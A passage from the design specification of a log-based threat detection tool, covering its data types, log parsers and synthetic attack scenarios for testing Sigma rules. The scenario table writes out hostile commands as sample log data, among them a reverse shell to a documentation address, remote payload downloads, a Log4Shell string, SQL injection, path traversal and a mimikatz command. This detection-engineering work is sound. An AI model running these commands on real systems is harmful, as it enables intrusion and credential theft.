  ruleType: 'sigma' | 'correlation' | 'system';   // system: raised by a monitor (§7.1), not a rule
  level: Level;
  status: AlertStatus;
  resolution: Resolution | null;
  note: string | null;
  dedupKey: string;
  groupKey: string | null;        // e.g. 'source.ip=203.0.113.45'
  host: string | null;
  techniques: string[];           // e.g. ['T1110.001']
  tactics: string[];              // ATT&CK shortnames derived from techniques, e.g. ['credential-access']
  entities: { ips: string[]; users: string[]; hosts: string[] };
  firstSeen: string;
  lastSeen: string;
  count: number;                  // matches folded into this alert
  author: string | null;          // DRL 1.1 attribution for SigmaHQ rules
  ruleUrl: string | null;
  license: 'DRL-1.1' | 'MIT' | null;
  createdAt: string;
  updatedAt: string;
}
```

### 3.3 RuleMeta

```ts
export interface RuleMeta {
  id: string;                     // Sigma id (UUID)
  name: string | null;            // Sigma `name`, used by correlation references
  title: string;
  description: string | null;
  type: 'sigma' | 'correlation';
  level: Level;
  status: string | null;          // stable | test | experimental
  author: string | null;
  references: string[];
  date: string | null;
  modified: string | null;
  tags: string[];
  techniques: string[];           // from tags 'attack.tNNNN[.NNN]', upper-cased
  tactics: string[];              // derived from techniques via data/mitre-attack
  logsource: LogSource | null;
  falsepositives: string[];
  origin: 'sigmahq' | 'centinela';
  path: string;                   // repo-relative
  url: string | null;             // https://github.com/SigmaHQ/sigma/blob/<commit>/rules/<path below rules/sigma>
  license: 'DRL-1.1' | 'MIT';
  supported: boolean;
  unsupportedReason: string | null;
  buildingBlock: boolean;         // referenced by a correlation with generate: false
  enabled: boolean;
}
```

The SigmaHQ commit is the one recorded in `rules/sigma/README.md`.

## 4. Log sources and parsers

Each parser says what it reads (`Parser.input`, S11): `line` for `linux_auth`, `nginx_access`, `apache_access` and `sysmon_linux`, a log line; `object` for `sysmon`, `windows_event`, `journald` and every later source whose events are JSON objects, the JSON text of one event. It decides what an NDJSON line becomes (§9). `syslog` and `fortigate` are `object` too, so the collector's envelope reaches them whole; a line of plain text still reaches them as text (§4.5). So is `m365_audit` (S17), one audit record of Microsoft 365 per line (§4.9).

Rule routing uses `logsources` (§5.2). Each parser sets them as follows:

| Source | `logsources` (primary first) |
| --- | --- |
| `linux_auth`, program `sshd` | `{product: linux, service: sshd}`, `{product: linux, service: auth}` |
| `linux_auth`, program `sudo` | `{product: linux, service: sudo}`, `{product: linux, service: auth}` |
| `linux_auth`, any other program | `{product: linux, service: auth}` |
| `nginx_access` | `{category: webserver}`, `{service: nginx}` |
| `apache_access` | `{category: webserver}`, `{service: apache}` |
| `windows_event`, Sysmon | the event ID's categories in the Sigma taxonomy (§4.4), then `{product: windows, service: sysmon}` |
| `windows_event`, Security | `{product: windows, service: security}`; event 4688 first `{product: windows, category: process_creation}` |
| `windows_event`, PowerShell | event 4104 first `{product: windows, category: ps_script}`; then `{product: windows, service: powershell}` |
| `windows_event`, any other channel | `{product: windows, service: <the channel's Sigma service>}`, or `{product: windows}` for a channel the taxonomy does not name or an event that names neither provider nor channel |
| `sysmon` | as `windows_event` for Sysmon; an event from another provider `{product: windows}`; an event that names neither provider nor channel is taken for Sysmon |
| `syslog` | `{product: <configured for the sender>, service: <program>}`; for `linux`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others (§4.5); without a product, `{service: <program>}` |
| `fortigate` | `{product: fortigate, service: <type>}` for `traffic`, `event` and `utm`; `{product: fortigate}` for anything else (§4.6) |
| `sysmon_linux` | `{product: linux, category: <c>}` for each Sigma category of the event ID (§4.4, §4.7), then `{product: linux, service: sysmon}` |
| `journald` | Sysmon's entries as `sysmon_linux`; any other entry `{product: linux, service: <program>}`, then `{product: linux, service: auth}` for the `auth` and `authpriv` facilities and `{product: linux, service: syslog}` for the others, as a `linux` syslog sender (§4.5, §4.8) |
| `m365_audit` | `{product: m365, service: audit}` for every record type (§4.9) |

### 4.1 Linux auth.log

Line formats: RFC 3164 `Oct 25 14:03:12 bastion-01 sshd[1234]: <message>` (no year, no zone: use `IngestContext.defaultYear` and `timezone`; if the result is more than 24 h after `receivedAt`, subtract one year) and RFC 3339 `2026-10-25T14:03:12.123456-05:00 bastion-01 sshd[1234]: <message>` (Ubuntu 23.10+ default). The `[pid]` part is optional. `host.name` comes from the line.

| Program | Message pattern (regex-like) | action | outcome | category | Extra fields |
| --- | --- | --- | --- | --- | --- |
| sshd | `Accepted (password\|publickey\|keyboard-interactive/pam\|gssapi-with-mic) for U from IP port P` | `ssh_login` | success | authentication | `ssh.method` |
| sshd | `Failed (password\|publickey\|none\|keyboard-interactive/pam) for (invalid user )?U from IP port P` | `ssh_login` | failure | authentication | `ssh.method`, `ssh.invalid_user` |
| sshd | `Invalid user U from IP( port P)?` | `ssh_invalid_user` | failure | authentication | `ssh.invalid_user=true` |
| sshd | `error: maximum authentication attempts exceeded for (invalid user )?U from IP port P ssh2 \[preauth\]` | `ssh_max_auth_exceeded` | failure | authentication | |
| sshd | `Connection closed by (authenticating\|invalid) user U IP port P \[preauth\]`, `Connection (closed\|reset) by IP port P( \[preauth\])?` | `ssh_preauth_close` | unknown | session | |
| sshd | `Received disconnect from IP port P:.*`, `Disconnected from (user U )?IP port P` | `ssh_disconnect` | unknown | session | |
| sshd | `pam_unix\(sshd:auth\): authentication failure; .* rhost=IP( +user=U)?` | `ssh_pam_auth_failure` | failure | authentication | |
| any | `pam_unix\((S):session\): session opened for user U(\(uid=N\))? by .*` | `session_opened` | success | session | `session.service=S` |
| any | `pam_unix\((S):session\): session closed for user U` | `session_closed` | success | session | `session.service=S` |
| sudo | `U : TTY=T ; PWD=D ; USER=R ; COMMAND=C` | `sudo_command` | success | process | `sudo.*` |
| sudo | `U : N incorrect password attempts? ; TTY=T ; PWD=D ; USER=R ; COMMAND=C` | `sudo_auth_failure` | failure | authentication | `sudo.*` |
| sudo | `pam_unix\(sudo:auth\): authentication failure; .* user=U` | `sudo_auth_failure` | failure | authentication | |
| sudo | `U : user NOT in sudoers ; TTY=T ; PWD=D ; USER=R ; COMMAND=C` | `sudo_not_in_sudoers` | failure | iam | `sudo.*` |
| useradd | `new user: name=U, UID=N, GID=N, home=H, shell=S(, from=.*)?` | `user_created` | success | iam | `user.id`, `group.id` |
| useradd, groupadd | `new group: name=G, GID=N` | `group_created` | success | iam | `group.name` |
| usermod, gpasswd | `add 'U' to (shadow )?group 'G'`, `user U added by \S+ to group G` | `user_added_to_group` | success | iam | `group.name` |
| passwd | `pam_unix\(passwd:chauthtok\): password changed for U` | `password_changed` | success | iam | |
| su | `\(to R\) U on \S+`, `Successful su for R by U` | `su_session` | success | authentication | `user.target.name=R` |
| su | `FAILED SU \(to R\) U on \S+`, `pam_authenticate: Authentication failure` | `su_failure` | failure | authentication | `user.target.name=R` |
| systemd-logind | `New session \S+ of user U\.` / `Removed session \S+\.` | `logind_session_new` / `logind_session_removed` | success | session | |
| any | anything else | `other` | unknown | other | |

`user` is the account the event is about (for sudo, the invoking user; the target goes to `sudo.target_user`).

### 4.2 Web access logs (nginx and Apache)

Combined format: `$remote_addr - $remote_user [$time_local] "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent"`, optionally followed by a request time. Time format `25/Oct/2026:14:03:12 -0500`.

- `action`: `http_request`, or `http_malformed` when the request line is not `METHOD SP target SP HTTP/x` (scanners send TLS handshakes and garbage to HTTP ports; keep them).
- `outcome`: `success` for status < 400, `failure` for ≥ 400.
- Sigma fields keep the raw, URL-encoded text (SigmaHQ rules list encoded variants themselves). `cs-uri-query` excludes the leading `?`. `-` means absent (omit the field).
- `url.query_decoded` holds a best-effort decoded copy for display only; rules do not use it.

### 4.3 Demo data scenarios (`packages/loggen`)

Company: "Andes Retail". Hosts: `bastion-01` (SSH jump host), `web-01`, `web-02` (nginx), `db-01`, the inventory application server `app-01` (S15: a Java service with Sysmon for Linux, which ships its journal as `journalctl -o json --all` writes it, `samples/app-01/journal.jsonl`, source `journald`), and the Windows workstations `ws-0142` and `ws-0187` with Sysmon (S5, `samples/<host>/sysmon.jsonl`) and their Security log (S13, `samples/<host>/security.jsonl`, source `windows_event`: nested on `ws-0142`, Winlogbeat's documents on `ws-0187`). IP plan: attackers from documentation ranges `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`; customers from the benchmarking range `198.18.0.0/15`; office and servers in `10.20.0.0/16`. No real people, domains or public addresses.

| Id | Host | What happens | ATT&CK | Expected detections |
| --- | --- | --- | --- | --- |
| `ssh-bruteforce` | bastion-01 | 300 failed passwords for `root`/`admin` from 203.0.113.45 within 4 minutes | T1110.001 | correlation `centinela-ssh-bruteforce` |
| `password-spray` | bastion-01 | one failed attempt for each of 25 usernames from 198.51.100.23, one every ~48 seconds (20 minutes), so the brute-force threshold is never reached | T1110.003 | correlation `centinela-ssh-password-spraying` |
| `bruteforce-success` | bastion-01 | 40 failures within 3 minutes, then `Accepted password for deploy` from 203.0.113.77 | T1110.001, T1078 | correlations `centinela-ssh-bruteforce` and `centinela-ssh-bruteforce-success` |
| `post-compromise` | bastion-01 | `deploy` runs two commands through sudo, so auth.log records them as `COMMAND=` lines: `/usr/bin/sh -c cd /tmp; wget http://203.0.113.77/x; chmod +x x` and `/usr/bin/bash -c bash -i >& /dev/tcp/203.0.113.77/4444 0>&1` | T1105, T1059.004 | SigmaHQ `lnx_shell_susp_commands.yml`, `lnx_shell_susp_rev_shells.yml` |
| `privileged-user` | bastion-01 | `useradd` creates `backup2` with `GID=27` (the line must contain `GID=27,`), then `usermod -aG sudo backup2` | T1136.001, T1098 | SigmaHQ `lnx_privileged_user_creation.yml`; correlation `centinela-privileged-account-created` |
| `sudo-not-allowed` | db-01 | `intern` (not in sudoers) tries sudo three times | T1548.003 | base rule `centinela-sudo-user-not-in-sudoers` |
| `web-recon` | web-01 | about 600 requests in 3 minutes from 192.0.2.10 with Nikto (`Nikto/2.5.0`) and gobuster (`gobuster/3.6`) user agents, mostly 404 | T1595.002 | SigmaHQ `web_susp_useragents.yml`; correlation `centinela-web-scanning-burst` |
| `sqli` | web-01 | GET requests from 192.0.2.10 with user agent `sqlmap/1.8` whose query strings contain `UNION%20ALL%20SELECT` and `%271%27%3D%271`, answered 200 or 500 (the rule ignores 404) | T1190 | SigmaHQ `web_sql_injection_in_access_logs.yml` and `web_susp_useragents.yml` |
| `path-traversal` | web-02 | `GET /download?file=../../../../etc/passwd` and `GET /download?file=..%252f..%252f..%252fetc%252fpasswd`; the rule reads only `cs-uri-query`, so the traversal must be in the query string | T1190 | SigmaHQ `web_path_traversal_exploitation_attempt.yml` |
| `log4shell-probe` | web-02 | user agent `${jndi:ldap://203.0.113.99:1389/Basic/Command/Base64/aWQ=}`; the rule matches JNDI-Exploit-Kit paths such as `/Basic/Command/Base64/`. Keep it out of the query string, where `=${` would also fire `web_ssti_in_access_logs.yml` | T1190 | SigmaHQ `web_jndi_exploit.yml` |
| `webshell` | web-01 | `GET /uploads/img.php?cmd=whoami`, then `GET /uploads/img.php?cmd=net+user` | T1505.003 | SigmaHQ `web_win_webshells_in_access_logs.yml` |
| `office-macro-powershell` | ws-0142 | Word opens a macro document from Downloads and starts `powershell.exe` | T1566.001, T1204.002, T1059.001 | SigmaHQ `proc_creation_win_office_susp_child_processes.yml` |
| `encoded-powershell` | ws-0142 | that PowerShell starts `powershell.exe -EncodedCommand <base64 of a Write-Output line>` | T1059.001, T1027 | SigmaHQ `proc_creation_win_powershell_encode.yml` |
| `certutil-download` | ws-0142 | `certutil.exe -urlcache -split -f http://203.0.113.50/inventario.txt ...`, its connection (event 3) and the file it writes (event 11) | T1105 | SigmaHQ `proc_creation_win_certutil_download.yml`, `proc_creation_win_certutil_download_direct_ip.yml`; `centinela-win-lolbin-network-connection`, `centinela-win-lolbin-file-drop` |
| `scheduled-task` | ws-0142 | `schtasks.exe /Create ... /TR "notepad.exe C:\Users\Public\Downloads\inventario.txt"` | T1053.005 | SigmaHQ `proc_creation_win_schtasks_creation.yml`, `proc_creation_win_schtasks_env_folder.yml` |
| `mshta-remote-hta` | ws-0187 | `mshta.exe http://203.0.113.60/aviso-pago.hta` and its connection | T1218.005 | SigmaHQ `proc_creation_win_mshta_http.yml`; `centinela-win-lolbin-network-connection` |
| `regsvr32-scriptlet` | ws-0187 | `regsvr32.exe /s /n /u /i:http://203.0.113.60/demo.sct scrobj.dll` | T1218.010 | SigmaHQ `proc_creation_win_regsvr32_network_pattern.yml` |
| `rundll32-proxy` | ws-0187 | `rundll32.exe C:\Users\Public\Downloads\aviso.dat,DllRegisterServer` | T1218.011 | SigmaHQ `proc_creation_win_rundll32_uncommon_dll_extension.yml` |
| `credential-dumping` | ws-0187 | an elevated `cmd.exe` runs `mk.exe "privilege::debug" "sekurlsa::logonpasswords" exit` | T1003.001 | SigmaHQ `proc_creation_win_hktl_mimikatz_command_line.yml` |
| `windows-bruteforce` | ws-0187 | Remote Desktop exposed by mistake: 60 network sign-ins (4625, type 3) fail for `administrador`, `admin` and `soporte` from 198.51.100.77 in about 3 minutes | T1110.001 | correlation `centinela-win-bruteforce` |
| `windows-bruteforce-success` | ws-0142 | 24 failures for the local support account `soporte` from 203.0.113.88, then the right password (4624, type 3) | T1110.001, T1078 | correlations `centinela-win-bruteforce` and `centinela-win-bruteforce-success` |
| `local-admin-added` | ws-0142 | in the same session `soporte` creates `soporte2` (4720) and adds it to the built-in Administrators group, `Administradores` on this Spanish Windows (4732, SID `S-1-5-32-544`) | T1136.001, T1098.007 | `centinela-win-local-admin-group-member-added`; SigmaHQ `win_security_user_added_to_local_administrators.yml` |
| `audit-log-cleared` | ws-0142 | `soporte` clears the Security log (1102) and signs out | T1685.005 | `centinela-win-audit-log-cleared`; SigmaHQ `win_security_audit_log_cleared.yml` |
| `java-app-rce` | app-01 | from 203.0.113.120, commands through a flaw of the Java inventory service: request threads of the JVM start `/bin/sh -c id`, then a shell that downloads `/tmp/.inv-cache` with wget and runs it; the script makes `/tmp/.inv-cron` (`@reboot`) the crontab of the service account `inventario` and opens a reverse shell to port 4444 (`bash -i`), in which the attacker runs `whoami`, `uname -a` and `cat /etc/passwd`. Every child of the JVM is logged with `-` as its parent (§4.7) | T1190, T1059.004, T1105, T1053.003, T1033 | SigmaHQ `proc_creation_lnx_curl_wget_exec_tmp.yml`, `proc_creation_lnx_wget_download_suspicious_directory.yml`, `file_event_lnx_wget_download_file_in_tmp_dir.yml`, `proc_creation_lnx_schedule_task_job_cron.yml`, `net_connection_lnx_back_connect_shell_dev.yml`, `net_connection_lnx_susp_malware_callback_port.yml`, `proc_creation_lnx_susp_interactive_bash.yml`; not `proc_creation_lnx_susp_java_children.yml`, which reads the parent |

Windows command lines only need to satisfy their rules and are inert (documentation addresses, a harmless encoded command, no real tool). Windows background traffic (service-host housekeeping all day; Outlook, Chrome, documents, proxy and mail connections and downloads on working days) must not trigger any rule at any level. Neither must the Security background: service sign-ins under SYSTEM with their special privileges all day, the inventory server's network sign-in every four hours (10.20.0.60), and on working days the user's sign-in after at most two mistyped passwords and a few screen unlocks. It leaves out sign-outs and locks, which two informational SigmaHQ rules match one by one (`docs/decisions/S13.md`, S13-09). The Security scenarios happen at night, Lima time; the Sysmon ones during working hours.

The inventory server's background (S15) must not trigger any rule at any level either: every ten minutes cron runs the stock export as `inventario` (CRON's PAM session and command line in the journal; Sysmon's process starts of `/bin/sh -c`, the export script and `gzip`, and the file it writes), the Java service connects to PostgreSQL on db-01 (10.20.0.21) every 15 to 25 minutes, and on working days an administrator signs in from the bastion with a key, reads the service's log with `journalctl` and sometimes restarts it with sudo, which starts a new JVM. The scenario's commands are inert: documentation addresses and a script that only sets up persistence.

Background traffic must not trigger `high`/`critical` alerts: admins logging in with public keys from the office range, at most two consecutive password typos by staff, cron sessions every 5 minutes, routine sudo (`apt`, `systemctl`, `journalctl`), logind sessions, customer browsing (`/`, `/products/*`, `/cart`, static assets), search engine bots, a few 404s (`/favicon.ico`, an occasional `/wp-login.php`).

`samples/ground-truth.json`:

```json
{
  "seed": 42,
  "start": "2026-10-20T00:00:00Z",
  "days": 3,
  "scenarios": [
    {
      "id": "ssh-bruteforce",
      "host": "bastion-01",
      "techniques": ["T1110.001"],
      "start": "2026-10-21T03:12:00Z",
      "end": "2026-10-21T03:16:00Z",
      "entities": { "ips": ["203.0.113.45"], "users": ["root", "admin"] },
      "expected": ["centinela-ssh-bruteforce"]
    }
  ]
}
```

`expected` lists rule `name`s for Centinela rules (§6) and rule file names (without `.yml`) for SigmaHQ rules. The end-to-end test requires every expected rule to alert for the scenario's entities within its time range; other alerts for the same scenario are allowed.

### 4.4 Windows event log (S5, S13)

`packages/server/src/parsers/windows/`: one JSON event per line, in any of four shapes (`schema.ts`):

- nested, as Windows exports and `rules/sigma/regression/**/*.json` write it: `{"Event": {"System": {"Provider": {"#attributes": {"Name": "..."}}, "EventID": 4625, "Channel": "Security", "Computer": "ws-0187", "Keywords": "0x8010000000000000", "TimeCreated": {"#attributes": {"SystemTime": "..."}}}, "EventData": {...}}}`, with `UserData` instead of `EventData` for some events (1102, 104);
- flat: `{"EventID": 1, "Computer": "WS-0142", "Channel": "...", "ProviderName": "...", "UtcTime": "...", "Image": "...", ...}`, every key also event data;
- Winlogbeat's: `{"@timestamp": "...", "winlog": {"event_id": "4625", "channel": "Security", "provider_name": "...", "computer_name": "...", "keywords": ["Audit Failure"], "event_data": {...}}}` (`event_id` a number in Winlogbeat 7, `user_data` instead of `event_data` for some events). The same event in nested and Winlogbeat form gives the same `NormalizedEvent`, apart from `message`;
- Fluent Bit's (its `winevtlog` input, S14): flat, with the keys its `pack.c` writes (`ProviderName`, `ProviderGuid`, `Qualifiers`, `EventID`, `Version`, `Level`, `Task`, `Opcode`, `Keywords` as `0x` and lower-case hexadecimal, or the number 0 when the event has none, `TimeCreated` as local time with its offset to the second, `2026-10-21 09:03:12 -0500`, `EventRecordID`, `ActivityID`, `RelatedActivityID`, `ProcessID`, `ThreadID`, `Channel`, `Computer`, `UserID`, `Message`), then the event data under `EventData` (with `event_data_as_map`, values typed as Windows types them: `UInt32` a number, `HexInt64` `0x` text, SIDs text) or, without names, under `StringInserts`. A flat record is Fluent Bit's when it has `EventData` or `StringInserts`, or both `ProviderGuid` and `EventRecordID`. Only `EventData` becomes fields: the envelope's other keys describe the record, not the event, and stay in the raw line, and `StringInserts` carry no names, so no rule can match them (the configuration Centinela makes asks for `EventData`). The same event in nested and Fluent Bit form gives the same `NormalizedEvent`, apart from `message` and a `ts` cut to the second for events without `UtcTime`.

What an event is comes from its provider, then its channel (`classify.ts`): the provider `Microsoft-Windows-Sysmon` is Sysmon whatever the channel says; otherwise the channel's Sigma service (`channels.ts`, the taxonomy appendix of the Sigma specification) decides, with `Security` and the two PowerShell operational channels read further. Without a channel, the Security auditing and PowerShell providers imply theirs. `windows_event` cannot tell what an event that names neither is: it becomes `other` with `{product: windows}`. `sysmon` is the same parser restricted to Sysmon: it takes an event that names neither for Sysmon, as S5 did, and an event from another provider becomes `other` with `{product: windows}`, so another provider's event 1 is never read as a process start.

Sysmon (`sysmon.ts`) has every event ID that the taxonomy gives a category. Each event also has `{product: windows, service: sysmon}`; an event ID the taxonomy does not name has only that.

| Event ID | action | category | Sigma categories |
| --- | --- | --- | --- |
| 1 | `process_start` | process | `process_creation` |
| 2 | `file_time_change` | file | `file_change` |
| 3 | `network_connection` | network | `network_connection` |
| 4, 16 | `sysmon_state_change`, `sysmon_config_change` | configuration | `sysmon_status` |
| 5 | `process_end` | process | `process_termination` |
| 6 | `driver_load` | driver | `driver_load` |
| 7 | `image_load` | library | `image_load` |
| 8 | `remote_thread_create` | process | `create_remote_thread` |
| 9 | `raw_disk_read` | file | `raw_access_thread` |
| 10 | `process_access` | process | `process_access` |
| 11 | `file_create` | file | `file_event` |
| 12 | `registry_key_create` (`EventType: CreateKey`), `registry_key_delete` (`DeleteKey`), `registry_value_delete` (`DeleteValue`), else `registry_change` | registry | `registry_add`, `registry_delete` or none, then `registry_event` |
| 13 | `registry_value_set` | registry | `registry_set`, `registry_event` |
| 14 | `registry_key_rename` | registry | `registry_rename`, `registry_event` |
| 15 | `file_stream_create` | file | `create_stream_hash` |
| 17, 18 | `pipe_create`, `pipe_connect` | file | `pipe_created` |
| 19, 20, 21 | `wmi_filter_register`, `wmi_consumer_register`, `wmi_binding_register` | configuration | `wmi_event` |
| 22 | `dns_query` | network | `dns_query` |
| 23 | `file_delete` | file | `file_delete` |
| 24 | `clipboard_change` | other | `clipboard_capture` |
| 25 | `process_tampering` | process | `process_tampering` |
| 26 | `file_delete_detected` | file | `file_delete_detected` |
| 27, 28 | `file_block_executable`, `file_block_shredding` (failure) | file | the same names |
| 29 | `file_executable_detected` | file | `file_executable_detected` |
| 255 | `sysmon_error` (failure) | configuration | `sysmon_error` |

Outcome `success` unless noted. `user` is the account in `User` (`DOMAIN\name` gives `user` and `user.domain`); `srcIp`/`srcPort` come from `SourceIp`/`SourcePort` for event 3 only, the remote end goes to `destination.ip`/`destination.port`.

The Security log (`security.ts`): each event below has an `action`, a `category` and an outcome; the audit result of the keywords (`Audit Success`, `Audit Failure`) overrides the outcome. The event must come from the provider that writes it (`Microsoft-Windows-Security-Auditing`, or `Microsoft-Windows-Eventlog` for 1102) or name none; any other Security event is `other`.

| Event ID | action | category | `user` |
| --- | --- | --- | --- |
| 4624, 4625 | `windows_logon` (success, failure) | authentication | `TargetUserName`; `srcIp`/`srcPort` from `IpAddress`/`IpPort` |
| 4634, 4647 | `windows_logoff` | session | `TargetUserName` |
| 4648 | `explicit_credentials_logon` | authentication | `SubjectUserName`; the credentials used in `user.target.*`; `srcIp` |
| 4672 | `special_privileges_assigned` | iam | `SubjectUserName` |
| 4688, 4689 | `process_start`, `process_end` | process | `TargetUserName` (Windows 10 and later), else `SubjectUserName` |
| 4697; 4698 to 4702 | `service_installed`; `scheduled_task_created`, `_deleted`, `_enabled`, `_disabled`, `_updated` | configuration | `SubjectUserName` |
| 4719 | `audit_policy_changed` | configuration | `SubjectUserName` |
| 4720, 4722 to 4726, 4738, 4740, 4767 | `user_created`, `user_enabled`, `password_change_attempt`, `password_reset`, `user_disabled`, `user_deleted`, `user_changed`, `user_locked_out`, `user_unlocked` | iam | `TargetUserName` |
| 4727, 4731, 4754 / 4730, 4734, 4758 / 4735, 4737, 4755 | `group_created` / `group_deleted` / `group_changed` | iam | none; the group in `group.name`, `group.domain`, `group.id` |
| 4728, 4732, 4756 / 4729, 4733, 4757 | `user_added_to_group` / `user_removed_from_group` | iam | the member's common name from `MemberName`, absent for a local account; `MemberSid` in `user.id`; the group in `group.*` |
| 1102 | `audit_log_cleared` | configuration | `SubjectUserName` |

`user.domain` and `user.id` come with the account. Event 4688 is also `{product: windows, category: process_creation}`, and every Security event gets the field names of pySigma's Windows audit pipeline next to its own, unless the data has them: `Image` (`NewProcessName`), `ParentImage` (`ParentProcessName`), `Details` (`NewValue`), `LogonId` (`SubjectLogonId`). SigmaHQ's process creation rules, written for Sysmon, read event 4688 as a backend with that pipeline would; fields that only Sysmon has (`OriginalFileName`, `Hashes`, `ParentCommandLine`, ...) stay absent, so items that need them do not match. Process ids in hexadecimal (`0x1cf4`) are read into `process.pid` and `process.parent.pid`.

PowerShell: event 4104 (a script block) is `powershell_script_block` (category process) with `{product: windows, category: ps_script}`; the channels' other events are `other`, by service only.

Fields (`fields.ts`): `EventData` keys become fields as Windows names them, with their spaces removed (`New Value` → `NewValue`, as SigmaHQ's rules write them); the children of the element under `UserData` (Winlogbeat's `user_data`, without `xml_name`) are added the same way. Keys that are not field names (`^[A-Za-z][A-Za-z0-9_]{0,127}$` once spaces are removed: dotted shipper keys, `@timestamp`, `#attributes`, `__proto__`) stay out, at most 256 per event, the first value of a name winning. From the envelope: `EventID` and `Provider_Name` always (they win over data of that name), `Computer` and `Channel` when the data has none (event 104 names the log it cleared in its own `Channel`), and `event.code`, `event.provider` and `winlog.channel`, from which `db/logsources.ts` rebuilds the logsources of a stored event, with Sysmon's `EventType`. An event stored before S13 has no `event.code` and keeps the logsources S5 gave it. Time is `UtcTime`, else `SystemTime`, `TimeCreated`, `@timestamp` or `winlog.time_created`, read as UTC; `host` is the computer, else the ingest context's. ECS-style keys are added next to the Sigma ones (§3.1).

The SigmaHQ regression samples are not JSON lines: each file is pretty-printed JSON, and 11 of the 441 files hold several objects back to back, so they are read with a streaming JSON decoder. A sample file is named `<rule id>.json` and sits in `rules/sigma/regression/windows/<rule folder>/<rule file name without .yml>/`; `info.yml` lists the rule under `rule_metadata` and the expected matches in `match_count`. Each sample is sent through the `windows_event` parser and must route to its rule and match (§13, `docs/rules-report.md`).

### 4.5 Syslog (S16)

`packages/server/src/parsers/syslog/`. A line is either the collector's envelope (it starts with `{`) or a syslog message as text, from a file, `npm run ingest` or a shipper (`envelope.ts`):

```json
{"message":"<86>Oct 21 14:03:12 bastion-01 sshd[1234]: Failed password for root from 203.0.113.45 port 50122 ssh2","product":"linux","transport":"tls","peer":"10.20.0.7","received":"2026-10-21T19:03:12.481Z","hosts":["bastion-01"]}
```

`product` must match `^[a-z][a-z0-9_-]{0,31}$`, `transport` is `udp`, `tcp`, `tls` or `mtls`, `peer` is an address and `received` a timestamp with its offset. `hosts` holds 1 to 32 patterns of at most 256 characters, each a host name (letters, digits, `.`, `_`, `-`, and `:` for an IPv6 address) or the start of one followed by `*`. Other keys are ignored. An envelope that fails these checks is rejected (`invalid syslog envelope`).

`hosts` is the list of hosts the sender's messages may name (§2.4, S16-R08). When a message names a host, in its header here or in `devname` for FortiGate (§4.6), and no pattern matches it, the message is rejected with `host not allowed for this sender`: it is never stored under another name. Patterns are compared like a token's hosts (§9): an exact name or a prefix, without regard to ASCII case, as text. A message that names no host takes the request's host, which is not checked against the list: the collector chose it. A line that is not an envelope, and an envelope without `hosts` (a shipper's own, an older collector's), are held to the token's scope alone, which is checked after this in every case. The envelope is read once: a message that is itself the JSON text of an envelope stays the text of an event.

Headers (`header.ts`): `<PRI>` (0 to 191; beyond it the line is rejected), then RFC 5424 (`VERSION TIMESTAMP HOSTNAME APP-NAME PROCID MSGID STRUCTURED-DATA MSG`, with `-` for a missing part, the structured data kept as written, a BOM before the message removed, and a MSGID longer than 32 characters cut there, between two characters, S16-R11) or RFC 3164 (`Mmm dd hh:mm:ss HOSTNAME TAG[PID]: MSG`, also with the RFC 3339 timestamp rsyslog writes in the same place, and without HOSTNAME when a tag follows the timestamp). A line without `<PRI>` is read with the RFC 3164 shapes, as a file line. A header Centinela does not know (a device's own format) leaves the whole text as the message. Timestamps without a year or an offset follow §4.1, with the receive time from the envelope, else `IngestContext.receivedAt`; a header without a timestamp gives the receive time, and a timestamp that is not a date rejects the line.

The event's `host` is the header's HOSTNAME, or the request's when the header names none; a HOSTNAME its sender may not name rejects the message and is never replaced (above); `process.name` and `process.pid` come from the tag, or from APP-NAME and PROCID. For the product `linux` the message is classified like an auth.log line (§4.1), so an SSH brute force sent over syslog gives the same events, logsources and alerts as the same lines read from the file (`test/e2e/collector.test.ts`); for any other product, or none, `action` is `other`. The program maps to the service SigmaHQ uses (`sshd-session` → `sshd`, `CRON` and `crontab` (S15) → `cron`, `freshclam` → `clamav`, `guacd` → `guacamole`), and for `linux` the facility decides between `auth` (4 and 10, what `/var/log/auth.log` holds) and `syslog`; a file line has no facility, so an auth message the classifier recognizes counts as `auth`. `message` is the syslog message as received, so keyword rules search it. `db/logsources.ts` rebuilds the logsources from `syslog.product`, `process.name`, `log.syslog.facility.code` and `action`.

### 4.6 FortiGate (S16)

`packages/server/src/parsers/fortigate/`: FortiOS's syslog in its default format, `<189>date=2026-10-21 time=14:03:12 devname="fw-01" devid="FGT60F..." eventtime=1792609392123456789 tz="-0500" logid="0000000013" type="traffic" subtype="forward" ...`, also behind an RFC 5424 or RFC 3164 header a relay adds, as text or in the collector's envelope (§4.5). The `csv` and `cef` formats are rejected with a reason that says to use the default one. FortiGate is the firewall the plan names when no pilot has chosen a device, as none had when S16 ran (`docs/decisions/S16.md`).

Pairs (`pairs.ts`): quoted values, with `\"` and `\\` escaped, or unquoted ones up to the next space, read in one pass. Keys outside `^[A-Za-z][A-Za-z0-9_-]{0,63}$` are skipped, the first value of a key wins, and at most 256 pairs are read. Every pair is a field under its FortiOS name, which is what SigmaHQ's FortiGate rules test (`action`, `cfgpath`).

Time: `eventtime` (epoch seconds, milliseconds, microseconds or nanoseconds, by its number of digits; ignored outside 2000 to 2100), else `date` and `time` with `tz` (`-0500`), else the wall time in `IngestContext.timezone`, else the header's, else the receive time. Host: `devname`, else the header's, else the request's; a `devname` or header host outside the `hosts` of the envelope rejects the message (§4.5).

| Log | action | category | outcome |
| --- | --- | --- | --- |
| `type=traffic` | `firewall_traffic` | network | `success` for accept, close, timeout, client-rst, server-rst and start; `failure` for deny, block and drop; `unknown` otherwise |
| `type=event`, logid 32001 or 32002 (administrator login) | `admin_login` | authentication | from `status` |
| `type=event`, logid 32003 | `admin_logout` | session | success |
| `type=event`, `action=ssl-login-fail` | `vpn_login` | authentication | failure |
| `type=event`, `action=tunnel-up` or `tunnel-down` | `vpn_tunnel_up`, `vpn_tunnel_down` | session | success |
| `type=event` with `cfgpath` (logid 44546 and 44547) | `config_change` | configuration | success |
| any other `event` | `firewall_event` | other | unknown |
| `type=utm` | `utm_<subtype>` | network | unknown |

